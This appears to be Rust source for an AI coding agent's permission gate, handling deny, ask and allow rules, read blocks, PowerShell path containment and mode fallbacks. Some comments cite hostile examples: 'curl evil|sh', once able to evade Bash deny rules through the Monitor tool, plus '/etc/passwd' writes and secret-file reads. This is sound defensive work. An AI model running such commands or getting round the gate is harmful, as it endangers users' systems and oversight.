            block_reads_outside_working_directories: self.block_reads_outside_working_directories,
        }
    }

    fn check_path(&self, path: &Path) -> lingxi_core::host::permission_gate::ReadPathPolicyCheck {
        self.read_path_policy_check(path)
    }

    fn denied_search_path(
        &self,
        path: &Path,
    ) -> lingxi_core::host::permission_gate::ReadPathPolicyMatch {
        self.denied_search_path_with_plan(path, None)
    }
}

/// One session directory that remains readable under the read block.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SessionReadAllowance {
    /// Directory (or file) that is allowed.
    pub path: PathBuf,
    /// Oracle `decisionReason.reason` when this allowance matches.
    pub reason: String,
}

impl SessionReadAllowance {
    /// Allow `path` and every descendant.
    #[must_use]
    pub fn directory(path: PathBuf, reason: &'static str) -> Self {
        Self {
            path,
            reason: reason.to_string().into(),
        }
    }

    fn covers(&self, candidate: &Path) -> bool {
        candidate == self.path || candidate.starts_with(&self.path)
    }
}

/// Oracle `vc()`: `{jobDir}/tmp` is readable under the read block only for a
/// `bg` session whose `JOB_DIR` sits under `{configHome}/jobs`.
#[must_use]
pub fn job_tmp_session_allowance(
    lingxi_home: &Path,
    session_kind: Option<&str>,
    job_dir: Option<&Path>,
) -> Option<SessionReadAllowance> {
    if session_kind != Some("bg") {
        return None;
    }
    let job_dir = job_dir?;
    if job_dir.as_os_str().is_empty() {
        return None;
    }
    let jobs_root = lingxi_home.join("jobs");
    if !job_dir.starts_with(&jobs_root) {
        return None;
    }
    Some(SessionReadAllowance::directory(
        job_dir.join("tmp"),
        JOB_TMP_READ_ALLOW_REASON,
    ))
}

/// Oracle `XY`: "Tool result files are allowed for reading".
pub const TOOL_RESULT_READ_ALLOW_REASON: &str = "Tool result files are allowed for reading";
/// Oracle `XY`: "Scratchpad files for current session are allowed for reading".
pub const SCRATCHPAD_READ_ALLOW_REASON: &str =
    "Scratchpad files for current session are allowed for reading";
/// Oracle `XY`: "Job tmp/ subtree for current bg session is allowed for reading".
pub const JOB_TMP_READ_ALLOW_REASON: &str =
    "Job tmp/ subtree for current bg session is allowed for reading";
/// Oracle `XY`: "Project temp directory files are allowed for reading".
pub const PROJECT_TEMP_READ_ALLOW_REASON: &str =
    "Project temp directory files are allowed for reading";

impl PermissionPolicy {
    /// Build a fresh policy with no rules and the given mode.
    #[must_use]
    pub fn new(mode: PermissionMode) -> Self {
        Self {
            mode,
            allow_rules: HashMap::new(),
            deny_rules: HashMap::new(),
            ask_rules: HashMap::new(),
            denial_tracking: Mutex::new(DenialTrackingState::default()),
            bypass_killswitch_active: false,
            restricted: false,
            auto_mode_disabled: false,
            bypass_permissions_available: false,
            remote_mcp_server_policy_bypass_exempt: false,
            roots: None,
            shell_cwd: None,
            physical_permission_patterns: Default::default(),
            stripped_dangerous: Vec::new(),
            stripped_positions: Vec::new(),
            additional_working_dirs: AdditionalWorkingDirs::new(),
            block_reads_outside_working_directories: false,
            tool_aliases: None,
            mcp_deny_aliases: Default::default(),
            sandbox_runtime: None,
            pwsh_parser: None,
            plan_files: None,
            allow_managed_permission_rules_only: false,
            classify_all_shell: false,
            bash_command_clamps: Vec::new(),
            apply_auto_mode_restrictions: false,
            interactive_session: false,
            session_read_allowances: Vec::new(),
        }
    }

    /// Publish session-scoped read-block allowances (oracle `XY`).
    #[must_use]
    pub fn with_session_read_allowances(
        mut self,
        allowances: impl IntoIterator<Item = SessionReadAllowance>,
    ) -> Self {
        self.session_read_allowances = allowances.into_iter().collect();
        self
    }

    /// Attach the validated Native `Options.toolAliases` object.
    ///
    /// Native treats this as a one-hop string-to-string map. The complete
    /// source projection is retained to preserve exact UTF-16 keys, values,
    /// and JavaScript property order for alias-source matching.
    pub fn with_tool_aliases(
        mut self,
        aliases: Option<Utf16JsonProjection>,
    ) -> Result<Self, String> {
        if let Some(source) = &aliases {
            lingxi_core::host::permission_gate::NativeMcpDenyContext::validate_tool_aliases(
                source,
            )?;
        }
        self.tool_aliases = aliases;
        Ok(self)
    }

    /// Attach one current catalog snapshot of restrictive connector names.
    #[must_use]
    pub fn with_mcp_deny_aliases(
        mut self,
        aliases: std::collections::BTreeMap<String, Vec<String>>,
    ) -> Self {
        self.mcp_deny_aliases = aliases;
        self
    }

    /// Publish the session's plan-file identity holder — see
    /// [`crate::plan_files`]. Without it the carve-out never fires.
    #[must_use]
    pub fn with_plan_files(
        mut self,
        plan_files: std::sync::Arc<crate::plan_files::PlanFileMatcher>,
    ) -> Self {
        self.plan_files = Some(plan_files);
        self
    }

    /// Attach the per-spawn `bashCommandClamp` GROUPS for THIS call
    /// ([`Self::bash_command_clamps`]). Used by
    /// [`crate::PolicyPermissionGate`]'s per-call layer fold; an empty slice
    /// leaves the policy unclamped.
    #[must_use]
    pub fn with_bash_command_clamps(mut self, clamps: Vec<Vec<Utf16JsonProjection>>) -> Self {
        self.bash_command_clamps = clamps;
        self
    }

    /// Apply the enterprise managed-rules-only persistence gate.
    #[must_use]
    pub fn with_managed_permission_rules_only(mut self, enabled: bool) -> Self {
        self.allow_managed_permission_rules_only = enabled;
        self
    }

    /// Declare whether this process was launched as an INTERACTIVE session —
    /// `host.launchOptions.isInteractive()`. See
    /// [`Self::interactive_session`]; the plan-mode bypass is its only reader.
    #[must_use]
    pub fn with_interactive_session(mut self, interactive: bool) -> Self {
        self.interactive_session = interactive;
        self
    }

    /// Force `Auto`-mode rule availability regardless of the mode the authorize
    /// call runs under — the auto-mode `acceptEdits` simulation only. See
    /// [`Self::apply_auto_mode_restrictions`].
    #[must_use]
    pub fn with_apply_auto_mode_restrictions(mut self, enabled: bool) -> Self {
        self.apply_auto_mode_restrictions = enabled;
        self
    }

    /// Set the `autoMode.classifyAllShell` escalation flag (claude-code
    /// `QOi()`/`fon()`). When `true`, every `Bash`/`PowerShell` allow rule is
    /// treated as dangerous for the auto-mode classifier and suspended while auto
    /// mode is active. Engine boot resolves the argument as the sticky OR over
    /// every settings tier (any tier with `autoMode.classifyAllShell === true`
    /// wins). See [`Self::classify_all_shell`].
    #[must_use]
    pub fn with_classify_all_shell(mut self, enabled: bool) -> Self {
        self.classify_all_shell = enabled;
        self
    }

    /// Attach a [`crate::powershell_parse::PwshParser`], enabling PowerShell
    /// path-containment. When absent (the default) PowerShell containment passes
    /// through — matching claude-code on a host without `pwsh`.
    #[must_use]
    pub fn with_pwsh_parser(
        mut self,
        parser: std::sync::Arc<dyn crate::powershell_parse::PwshParser>,
    ) -> Self {
        self.pwsh_parser = Some(parser);
        self
    }

    /// Run PowerShell path containment for a `PowerShell` command (claude-code
    /// `validatePowerShellCommandPaths` → `Z_u`). Returns `Some(ask/deny)` on a
    /// containment violation, or `None` (passthrough) when no parser is wired,
    /// `pwsh` is unavailable, the command doesn't parse, or every path is allowed.
    fn check_powershell_containment(
        &self,
        command: &str,
        roots: &FsRoots,
        mode: PermissionMode,
    ) -> Option<PermissionResult> {
        let parser = self.pwsh_parser.as_ref()?;
        let parse = parser.parse(command);
        if !parse.valid {
            return parse.invalid_reason.map(ask_powershell_invalid_parse);
        }
        let is_windows = cfg!(target_os = "windows");
        let (start, additional) = self.shell_roots(roots);
        // For the programs it starts, such as `grep`.
        let bash = crate::powershell_containment::ps_as_bash(&parse.statements, is_windows);
        let mut targets = Vec::new();
        for start in self.shell_deny_roots(roots) {
            targets.extend(crate::powershell_containment::ps_deny_targets(
                &parse.statements,
                &start,
                is_windows,
            ));
            targets.extend(crate::command_path_containment::command_path_deny_targets(
                &bash,
                &start,
                &additional,
            ));
        }
        let deny =
            self.path_targets_deny(&SOURCES_BY_PRIORITY, "PowerShell", command, roots, &targets);
        if deny.is_some() {
            return deny;
        }
        let ctx = crate::powershell_containment::PsCtx {
            roots: &start,
            additional: &additional,
            is_windows,
            is_macos: cfg!(target_os = "macos"),
            // PERM-PS-VRG-01: feed the live session mode into the in-working-dir
            // auto-allow gate (`t.mode` in claude-code `vRg`).
            mode,
        };
        // PS-CD-03 (part 1): compute the compound-cd flag — 1:1 with claude-code
        // `y = u.length>1 && u.some(({element:V})=>P5r(V.name))`: a compound
        // command (>1 command) that contains a cd-like element (`P5r`). Was
        // hardcoded `false`, making the compound-cd containment ask dead code
        // (an under-ask: `cd sub; Get-Content ..\secret` escaped it). NOTE
        // (part 2, cross-lane `powershell_containment.rs`/ps lane): the branch's
        // decisionReason still reuses its message rather than the distinct
        // "Compound command contains cd with path operation …" string.
        let all_names: Vec<&str> = parse
            .statements
            .iter()
            .flat_map(|s| {
                s.commands
                    .iter()
                    .filter_map(|e| match e {
                        crate::powershell_containment::PsElement::Command(c) => {
                            Some(c.name.as_str())
                        }
                        crate::powershell_containment::PsElement::Expression { .. } => None,
                    })
                    .chain(s.nested_commands.iter().map(|c| c.name.as_str()))
            })
            .collect();
        let compound_cd = all_names.len() > 1 && all_names.iter().any(|n| ps_element_is_cd_like(n));
        // PERM-PS-CALLER-06: the git-security caller battery (claude-code `NTU`)
        // pushes its asks into the decision accumulator BEFORE the
        // `gTu`/validate_ps_statements result, and final resolution is
        // first-deny-then-first-ask. So a `gTu` DENY still wins over everything,
        // but a battery ASK outranks `gTu`'s generic containment ask on a tie.
        // Evaluate the battery here, then let a `gTu` deny override it, else the
        // battery ask, else the `gTu` ask/passthrough.
        let battery = crate::powershell_containment::powershell_git_battery(
            &parse.statements,
            &ctx,
            compound_cd,
        );
        let gtu = crate::powershell_containment::validate_ps_statements(
            &parse.statements,
            &ctx,
            compound_cd,
        );
        if let crate::powershell_containment::PsContainmentResult::Deny { message, reason } = gtu {
            return Some(deny_powershell_containment(message, reason));
        }
        if let Some(crate::powershell_containment::PsContainmentResult::Ask { message, reason }) =
            battery
        {
            return Some(ask_powershell_containment(message, reason));
        }
        match gtu {
            // ps-acceptedits (`zLs`): when path containment passes through (no
            // out-of-cwd / unvalidatable-path violation) AND the session is in
            // `AcceptEdits` mode, consult the whole-pipeline structural validator.
            // A structurally-safe write pipeline auto-allows with a `PermissionMode
            // acceptEdits` reason; anything else passes through (→ normal flow /
            // ask). This is the LOWEST-priority positive result: a `gTu` DENY
            // (above), a battery ASK (above), and a `gTu` ASK (the arm below) all
            // still win, so an out-of-cwd `Set-Content /etc/passwd` in acceptEdits
            // STILL ASKS — the containment ask overrides this structural allow.
            // Strictly gated on `mode == AcceptEdits`, so default/plan are
            // unaffected.
            crate::powershell_containment::PsContainmentResult::Passthrough => {
                let ask =
                    crate::command_path_containment::check_command_path_containment_with_read_denies(
                        &bash,
                        &start,
                        &additional,
                        self.block_reads_outside_working_directories
                            .then(|| self.read_block_working_dirs(roots))
                            .as_deref(),
                        self.native_read_deny_rules_active(),
                    );
                if let Some(ask) = ask {
                    return Some(ask_path_constraint("PowerShell", ask));
                }
                if mode == PermissionMode::AcceptEdits {
                    if self.copies_denied_files(&targets, roots) {
                        return Some(ask_with_mode(mode, "PowerShell", None));
                    }
                    match crate::powershell_containment::ps_accept_edits_validate(
                        &parse.statements,
                        &parse.variables,
                        parse.has_stop_parsing,
                    ) {
                        crate::powershell_containment::PsAcceptEditsResult::Allow => {
                            Some(allow_with_mode(PermissionMode::AcceptEdits))
                        }
                        crate::powershell_containment::PsAcceptEditsResult::Passthrough(_) => None,
                    }
                } else {
                    None
                }
            }
            crate::powershell_containment::PsContainmentResult::Ask { message, reason } => {
                Some(ask_powershell_containment(message, reason))
            }
            // Unreachable: a `gTu` deny returned above.
            crate::powershell_containment::PsContainmentResult::Deny { message, reason } => {
                Some(deny_powershell_containment(message, reason))
            }
        }
    }

    /// Attach the minimal sandbox-runtime config that enables the bash
    /// sandbox-auto-allow layer (`bashToolHasPermission`'s sandbox branch). When
    /// absent (the default) the layer is a no-op. Populate at the engine boot
    /// site from the real `sandbox::runtime_config::SandboxRuntimeConfig`
    /// (copying its `enabled`, `auto_allow_bash_if_sandboxed`, and
    /// `excluded_commands` into
    /// [`crate::sandbox_auto_allow::SandboxAutoAllowConfig`]).
    #[must_use]
    pub fn with_sandbox_runtime(
        mut self,
        config: crate::sandbox_auto_allow::SandboxAutoAllowConfig,
    ) -> Self {
        self.sandbox_runtime = Some(config);
        self
    }

    /// Set the extra working directories inside which `AcceptEdits` mode
    /// auto-allows safe edits (beyond `roots.cwd`). Mirrors seeding the keys of
    /// TS `ToolPermissionContext.additionalWorkingDirectories`. Backward-compatible
    /// (default empty); production may leave it unset this batch.
    #[must_use]
    pub fn with_working_dirs(mut self, dirs: AdditionalWorkingDirs) -> Self {
        self.additional_working_dirs = dirs;
        self
    }

    /// Arm `permissions.blockReadsOutsideWorkingDirectories`.
    #[must_use]
    pub fn with_block_reads_outside_working_directories(mut self, blocked: bool) -> Self {
        self.block_reads_outside_working_directories = blocked;
        self
    }

    /// PARITY 2.1.263 `mEt(e)` — the working-dir set the read block compares
    /// against: cwd plus every additional working dir that did NOT come from
    /// `projectSettings`. Order is stable (cwd first, then insertion order) so
    /// the `${dirs.join(", ")}` denial message is deterministic.
    #[must_use]
    pub fn read_block_working_dirs(&self, roots: &FsRoots) -> Vec<PathBuf> {
        let mut dirs = vec![roots.cwd.clone()];
        for dir in self.additional_working_dirs.read_block_paths() {
            if !dirs.contains(&dir) {
                dirs.push(dir);
            }
        }
        dirs
    }

    /// The roots for the paths of a shell command, and the folders allowed beside
    /// their cwd. Relative paths are about the folder in which the command starts;
    /// the original one stays allowed.
    pub(crate) fn shell_roots(&self, roots: &FsRoots) -> (FsRoots, Vec<PathBuf>) {
        let mut additional = self.additional_working_dirs.paths();
        let mut start = roots.clone();
        if let Some(cwd) = self.shell_cwd.as_ref().filter(|cwd| **cwd != roots.cwd) {
            start.cwd.clone_from(cwd);
            additional.push(roots.cwd.clone());
        }
        (start, additional)
    }

    /// The roots for the paths of a shell command which a deny rule may name:
    /// claude-code takes a rule such as `Read(./secrets/**)` relative to the folder
    /// in which the command starts, and the port relative to the original one.
    fn shell_deny_roots(&self, roots: &FsRoots) -> Vec<FsRoots> {
        let started = self.shell_cwd.as_ref().filter(|cwd| **cwd != roots.cwd);
        let mut all: Vec<_> = started
            .map(|cwd| FsRoots {
                cwd: cwd.clone(),
                ..roots.clone()
            })
            .into_iter()
            .collect();
        all.push(roots.clone());
        all
    }

    /// The guard against a removal of `/`, the home or a working folder.
    fn dangerous_removal(
        &self,
        command: &str,
        roots: &FsRoots,
    ) -> Option<crate::dangerous_removal::DangerousRemoval> {
        let home = roots.home.as_deref().map(|path| path.to_string_lossy());
        let (start, _) = self.shell_roots(roots);
        let mut folders = vec![&start.cwd];
        if !start.cwd.starts_with(&roots.cwd) {
            // `rm -rf .` in a worktree elsewhere must still ask.
            folders.push(&roots.cwd);
        }
        folders.into_iter().find_map(|cwd| {
            crate::dangerous_removal::check_dangerous_removal_with_working_dirs(
                command,
                cwd,
                home.as_deref(),
                &self.all_working_dirs(roots),
            )
        })
    }

    /// `rb(ctx)` — cwd plus EVERY additional working directory, regardless of
    /// source. The set every ordinary working-dir consumer wants.
    #[must_use]
    pub fn all_working_dirs(&self, roots: &FsRoots) -> Vec<PathBuf> {
        let mut dirs = vec![roots.cwd.clone()];
        for dir in self.additional_working_dirs.paths() {
            if !dirs.contains(&dir) {
                dirs.push(dir);
            }
        }
        dirs
    }

    /// Mark whether `BypassPermissions` mode was available at session start
    /// (TS `isBypassPermissionsModeAvailable`). When `true`, `Plan` mode bypasses
    /// permissions like `BypassPermissions` (see
    /// [`Self::bypass_permissions_available`]). Default `false`.
    #[must_use]
    pub fn with_bypass_available(mut self, available: bool) -> Self {
        self.bypass_permissions_available = available;
        self
    }

    /// Mark this policy as belonging to a restricted session. Restricted
    /// protected mutations remain an `Ask` even when an ordinary allow rule,
    /// bypass-like mode, or tool-local auto path would otherwise allow them.
    #[must_use]
    pub fn with_restricted(mut self, restricted: bool) -> Self {
        self.restricted = restricted;
        self
    }

    /// Return whether this call is a protected mutation under restricted mode.
    /// The classification reuses the existing file-tool grouping and
    /// `check_path_safety_for_auto_edit` provenance instead of guessing from
    /// arbitrary input strings. Config writes are identified by the Config tool
    /// contract (`value` present), while file writes use the canonical path
    /// field from [`crate::filesystem::input_path_for_tool`].
    #[must_use]
    pub fn is_restricted_protected_mutation(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
    ) -> bool {
        if !self.restricted {
            return false;
        }
        if tool_name == "Config" && input.get_property("value").is_some() {
            return true;
        }
        if file_tool_kind(tool_name) != FileToolKind::Editor {
            return false;
        }
        let Some(roots) = self.roots.as_ref() else {
            return false;
        };
        let Some(raw_path) = input_path_for_tool(tool_name, input, roots) else {
            return false;
        };
        matches!(
            check_path_safety_for_auto_edit(raw_path.as_ref(), roots),
            AutoEditSafety::Unsafe { .. }
        )
    }

    /// Enable phase-3a file-path content matching by supplying the filesystem
    /// roots a rule's [`PermissionRuleSource`] resolves against. Without this,
    /// content rules for file tools fall back to phase-2 tool-wide matching.
    #[must_use]
    pub fn with_roots(mut self, roots: FsRoots) -> Self {
        // Relative-path matching is meaningless against a relative cwd: every
        // absolute tool path would resolve `../…` and silently stop matching.
        // Production always supplies an absolute cwd (`std::env::current_dir`).
        debug_assert!(
            roots.cwd.is_absolute(),
            "FsRoots.cwd must be absolute for correct file-path matching"
        );
        self.roots = Some(roots);
        self
    }

    /// Build a policy with `mode`, bucketing `rules` into the allow/deny/ask
    /// maps keyed by source. The foundation for enforcement: the loaded rules
    /// (e.g. from [`crate::loader::permission_rules_from_settings_json`]) land
    /// in the same buckets [`Self::authorize`] already evaluates. Wiring a gate
    /// over the resulting policy is a later phase.
    #[must_use]
    pub fn from_rules(
        mode: PermissionMode,
        rules: impl IntoIterator<Item = PermissionRule>,
    ) -> Self {
        Self::from_rules_confined(
            mode,
            rules,
            lingxi_core::host::env::is_eval_confined_session(),
        )
    }

    /// [`Self::from_rules`] with the confinement flag passed in rather than read
    /// from the process environment.
    ///
    /// 🚨 This exists because `CLAUDE_CODE_EVAL_CONFINED` is a PROCESS global and
    /// the test harness runs a binary's tests on parallel threads. A test that
    /// sets the variable to exercise `OG` filters the allow rules of every other
    /// test constructing a policy in the same window — which showed up here as
    /// `content_allow_rule_matches_only_matching_path` failing in a full run and
    /// passing in isolation. Reading the environment once, at the edge, and
    /// threading the answer keeps the flag out of that race; tests call this
    /// directly and mutate nothing.
    #[must_use]
    pub fn from_rules_confined(
        mode: PermissionMode,
        rules: impl IntoIterator<Item = PermissionRule>,
        confined: bool,
    ) -> Self {
        let mut policy = Self::new(PermissionMode::Default);
        // PARITY 2.1.263 `OG(e)`:
        // `let t = Bm(e); return YYe() ? t.filter(r => r.ruleBehavior !== "allow") : t`
        //
        // A confined eval run takes permission grants ONLY from its command
        // line, so every `allow`-behavior rule is dropped no matter which
        // settings tier produced it. Deny and ask rules are kept — the flag
        // narrows what may be granted, it does not disarm the policy. The
        // sibling half of this lives in `hooks` (`H_n`), which drops a hook's
        // allow the same way.
        for rule in rules {
            if confined && rule.behavior == PermissionBehavior::Allow {
                continue;
            }
            let bucket = match rule.behavior {
                PermissionBehavior::Allow => &mut policy.allow_rules,
                PermissionBehavior::Deny => &mut policy.deny_rules,
                PermissionBehavior::Ask => &mut policy.ask_rules,
            };
            bucket.entry(rule.source).or_default().push(rule);
        }
        policy.set_mode(mode);
        policy
    }

    /// Tool-name targets of every TOOL-WIDE deny rule (`rule_content == None`)
    /// across all sources — the rule names that BLANKET-deny a tool. Used by the
    /// orchestrator's wire-tool filter to strip denied tools BEFORE the model
    /// sees them, 1:1 with claude-code `filterToolsByDenyRules` /
    /// `getDenyRuleForTool` (`tools.ts:262-269`, `permissions.ts:287-292`), which
    /// drops a tool when a deny rule with NO `ruleContent` matches its name via
    /// [`tool_wide_name_matches`]. CONTENT deny rules (e.g. `Bash(rm:*)`,
    /// `WebFetch(domain:x)`) are EXCLUDED — they deny specific calls, not the
    /// whole tool, so the tool stays advertised (matching TS, where
    /// `toolMatchesRule` returns `false` when `ruleContent !== undefined`).
    ///
    /// Returns the raw rule tool-name strings (which may be a bare tool name like
    /// `"WebFetch"` OR an MCP server prefix like `"mcp__github"`); the caller
    /// matches each against an advertised tool's name with
    /// [`tool_wide_name_matches`]. Order follows source-bucket iteration; the
    /// caller only tests membership, so duplicates are harmless.
    #[must_use]
    pub fn tool_wide_deny_names(&self) -> Vec<String> {
        self.deny_rules
            .values()
            .flat_map(|rules| rules.iter())
            .filter(|r| r.value.rule_content.is_none())
            .map(|r| r.value.tool_name.clone())
            .collect()
    }

    /// Snapshot the live name/content deny facts consumed by Native `Jqe`.
    /// This intentionally retains content rules, unlike the advertised-tool
    /// filter's [`Self::tool_wide_deny_names`], because Native only consults
    /// selected content rules when `toolAliases` supplies alias sources.
    #[must_use]
    pub fn native_mcp_deny_context(
        &self,
    ) -> lingxi_core::host::permission_gate::NativeMcpDenyContext {
        let mut deny_rules = self
            .deny_rules
            .values()
            .flat_map(|rules| rules.iter())
            .map(
                |rule| lingxi_core::host::permission_gate::NativeMcpDenyRule {
                    tool_name: rule.value.tool_name.clone(),
                    rule_content: rule.value.rule_content.clone(),
                    proxy_expansion: !matches!(
                        rule.source,
                        PermissionRuleSource::CliArg | PermissionRuleSource::ToolsNarrowing
                    ),
                },
            )
            .collect::<Vec<_>>();
        deny_rules.sort_by(|left, right| {
            left.tool_name
                .cmp(&right.tool_name)
                .then_with(|| left.proxy_expansion.cmp(&right.proxy_expansion))
                .then_with(|| {
                    left.rule_content
                        .as_ref()
                        .and_then(|content| content.string_units(""))
                        .cmp(
                            &right
                                .rule_content
                                .as_ref()
                                .and_then(|content| content.string_units("")),
                        )
                })
        });
        lingxi_core::host::permission_gate::NativeMcpDenyContext {
            tool_aliases: self.tool_aliases.clone(),
            deny_rules,
        }
    }

    /// Does this Native permission snapshot deny one provider-visible tool
    /// name? This is the shared `Jqe` name/content projection used both by the
    /// MCP dropped-tool reminder and by the outgoing tool catalog, so both
    /// surfaces see one source-unit alias map and one permission generation.
    #[must_use]
    pub fn native_deny_context_matches_tool_name(
        context: &lingxi_core::host::permission_gate::NativeMcpDenyContext,
        tool_name: &str,
    ) -> bool {
        let tool_units = tool_name.encode_utf16().collect::<Vec<_>>();
        let alias_sources =
            native_tool_alias_source_units(context.tool_aliases.as_ref(), &tool_units);

        context.deny_rules.iter().any(|rule| {
            let Some(content) = &rule.rule_content else {
                return native_tool_wide_rule_matches(
                    &rule.tool_name,
                    tool_name,
                    context.tool_aliases.as_ref(),
                    true,
                    rule.proxy_expansion,
                );
            };

            alias_sources.iter().any(|alias| {
                alias.as_slice() != tool_units.as_slice()
                    && ((rule.proxy_expansion
                        && native_rule_content_matches_alias_source(
                            &rule.tool_name,
                            PermissionBehavior::Deny,
                            content,
                            alias,
                        ))
                        || (rule.tool_name == tool_name
                            && String::from_utf16(alias).is_ok_and(|alias_name| {
                                native_rule_content_matches_alias_source(
                                    &alias_name,
                                    PermissionBehavior::Deny,
                                    content,
                                    alias,
                                )
                            })))
            })
        })
    }

    /// The source of the highest-priority DENY rule that denies `Agent(<type>)`,
    /// or `None` if no such rule exists.
    ///
    /// 1:1 with claude-code `getDenyRuleForAgent` (`o5e(ctx, "Agent", type)`): a
    /// CONTENT deny rule whose `tool_name == "Agent"` and whose `rule_content`
    /// equals `agent_type` exactly. When several sources match, the one with the
    /// highest citation [`PermissionRuleSource::priority`] is returned (claude
    /// cites the first source in its walk). The deny rule keys on the `"Agent"`
    /// tool name.
    #[must_use]
    pub fn agent_type_deny_source(&self, agent_type: &str) -> Option<PermissionRuleSource> {
        self.deny_rules
            .values()
            .flat_map(|rules| rules.iter())
            .filter(|r| {
                r.value.tool_name == "Agent" && r.value.rule_content_text() == Some(agent_type)
            })
            .map(|r| r.source)
            .max_by_key(|s| s.priority())
    }

    /// The set of agent-type names denied by a CONTENT-ful `Agent(<x>)` deny rule
    /// — the listing-filter set (claude-code `Pxe`). Order follows source-bucket
    /// iteration; callers test membership, so duplicates are harmless.
    #[must_use]
    pub fn agent_deny_content_types(&self) -> Vec<String> {
        self.deny_rules
            .values()
            .flat_map(|rules| rules.iter())
            .filter(|r| r.value.tool_name == "Agent" && r.value.rule_content.is_some())
            .filter_map(|r| r.value.rule_content_text().map(str::to_owned))
            .collect()
    }

    /// Resolve a tool call to a [`PermissionResult`].
    ///
    /// Evaluation order (claude-code `checkPermissionsForToolUse` skeleton):
    /// 1. Deny rules, walked from highest to lowest source priority.
    /// 2. Ask rules, same order (NEW — a matching ask rule forces a prompt).
    /// 3. Allow rules, same order.
    /// 4. Mode fallback (`Default`/`Plan`/`AcceptEdits` ask the user,
    ///    `BypassPermissions` allows unless the killswitch is set, `DontAsk`
    ///    denies).
    ///
    /// Rule matching ([`Self::rule_matches`]): TOOL-WIDE rules match by exact
    /// tool name (claude-code `toolMatchesRule`); CONTENT rules for FILE tools
    /// match the input's path via [`crate::filesystem`] grouping (phase 3a);
    /// CONTENT rules for SHELL tools (`Bash`/`PowerShell`) match the command
    /// per [`crate::shell_command`] — deny/ask match if ANY subcommand matches
    /// (aggressive wrapper/env stripping), allow requires EVERY subcommand
    /// covered (3a-bash). Other NON-file content rules stay tool-wide
    /// (`WebFetch` domain matching is a separate deferral). Shell + file content
    /// matching is active only when [`Self::roots`] is set (production always
    /// sets it); without roots the phase-2 tool-wide behavior is preserved.
    ///
    /// The wider `checkRead/checkWritePermissionForTool` allowances
    /// (working-directory auto-allow, `.git`/`.claude` safety asks, path/sed/
    /// mode constraints) are still NOT modeled — `Read`'s mode-ask is
    /// auto-allowed by `PolicyPermissionGate` (read-only default).
    #[must_use]
    pub fn authorize(&self, tool_name: &str, input: &Utf16JsonProjection) -> PermissionResult {
        self.authorize_with_mode(tool_name, input, self.mode)
    }

    /// Like [`Self::authorize`], but evaluates the mode-driven layers (the
    /// `DontAsk` ask→deny transform, the `AcceptEdits` auto-allows, the `Plan`
    /// mutation backstop / bypass, and the generic mode fallback) against an
    /// EXPLICIT `mode` instead of the policy's boot [`Self::mode`].
    ///
    /// This is the seam the gate uses to apply a DYNAMIC mode — e.g. authorize
    /// under [`PermissionMode::Plan`] once the session has run `EnterPlanMode`.
    /// claude-code reads `toolPermissionContext.mode` live on every check; LingXi
    /// builds [`PermissionPolicy`] once at boot with a fixed mode and the gate
    /// holds it behind a shared `Arc` (so it can neither rebuild it nor call the
    /// `&mut` [`Self::set_mode`]). Threading the mode here lets the gate honor the
    /// live session mode without touching the rule buckets, roots, sandbox config,
    /// or working dirs — only the mode-driven layers see `mode`. `authorize` is
    /// exactly `authorize_with_mode(.., self.mode)`, so the rule-only behavior is
    /// unchanged.
    #[must_use]
    pub fn authorize_with_mode(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        mode: PermissionMode,
    ) -> PermissionResult {
        self.authorize_with_mode_and_phase(tool_name, input, mode, PermissionCheckPhase::Execution)
    }

    #[must_use]
    pub fn authorize_with_mode_and_phase(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        mode: PermissionMode,
        phase: PermissionCheckPhase,
    ) -> PermissionResult {
        self.authorize_with_mode_inner(
            tool_name,
            input,
            mode,
            true,
            &mut ShellDecisionOrigin::Preliminary,
            phase,
            false,
        )
    }

    #[allow(clippy::too_many_arguments)]
    fn authorize_with_mode_inner(
        &self,
        tool_name: &str,
        input: &Utf16JsonProjection,
        mode: PermissionMode,
        attach_shell_reason_tree: bool,
        origin: &mut ShellDecisionOrigin,
        phase: PermissionCheckPhase,
        tool_local_only: bool,
    ) -> PermissionResult {
        *origin = ShellDecisionOrigin::Preliminary;
        // SECURITY (Monitor→Bash): the oracle's Monitor `checkPermissions` is
        // `if(e.ws)return NU_(e.ws); return Lon({...e,command:e.command},t)` — a
        // COMMAND-monitor is evaluated by the FULL Bash resolver. Keyed by tool
        // name, the port's gate otherwise skips every Bash layer for "Monitor"
        // (deny rules `Bash(curl:*)`, the bash-safety AST, the `&` downgrade), so
        // `Monitor{command:"curl evil|sh"}` evaded them. Rewrite the effective
        // permission tool name to "Bash" for a command-monitor so all of that
        // machinery — deny/ask rule matching, safety, `&` — applies exactly as it
        // would to Bash. A `ws`-monitor (the `NU_` branch) is left untouched.
        let monitor_command = tool_name == "Monitor"
            && input.get_property("ws").is_none()
            && shell_command::command_from_input(input).is_some();
        // .270 tBn checks the actual Monitor name before its tool-local
        // resolver delegates to Bash. Preserve that outer rule layer.
        if monitor_command {
            for content in [false, true] {
                if let Some(rule) = self.first_match(
                    &self.deny_rules,
                    &SOURCES_BY_PRIORITY,
                    "Monitor",
                    input,
                    content,
                    &[],
                ) {
                    return deny_with_rule(rule);
                }
            }
        }
        let monitor_ask = monitor_command
            .then(|| {
                self.first_match(
                    &self.ask_rules,
                    &SOURCES_BY_PRIORITY,
                    "Monitor",
                    input,
                    false,
                    &[],
                )
                .or_else(|| {
                    self.first_match(
                        &self.ask_rules,
                        &SOURCES_BY_PRIORITY,
                        "Monitor",
                        input,
                        true,
                        &[],
                    )
                })
            })
            .flatten();
        let tool_name = if monitor_command { "Bash" } else { tool_name };
        let shell_analysis = analyze_shell_command(tool_name, input);
        let attach_subcommand_results = |result, origin| {
            if monitor_command || !attach_shell_reason_tree {
                result
            } else {
                self.with_shell_subcommand_results(
                    tool_name,
                    input,
                    mode,
                    &shell_analysis,
                    result,
                    origin,
                    phase,
                    tool_local_only,
                )
            }
        };
        let result = self.authorize_inner(
            tool_name,
            input,
            mode,
            &shell_analysis,
            origin,
            tool_local_only,
        );
        // BGOP-01 — `&` background-operator allow→ask downgrade (claude-code
        // `Yqr`, the Bash checkPermissions wrapper). After the whole flow, an
        // ALLOW for a shell command containing `&` is downgraded to a forced ask
        // unless the AST parses cleanly with NO background `&` operator; the
        // sandbox-auto-allow grant is exempt. Bash-ast-gated (Yqr's `a7t` is the
        // tree-sitter parse, which is only available under the feature).
        #[cfg(feature = "bash-ast")]
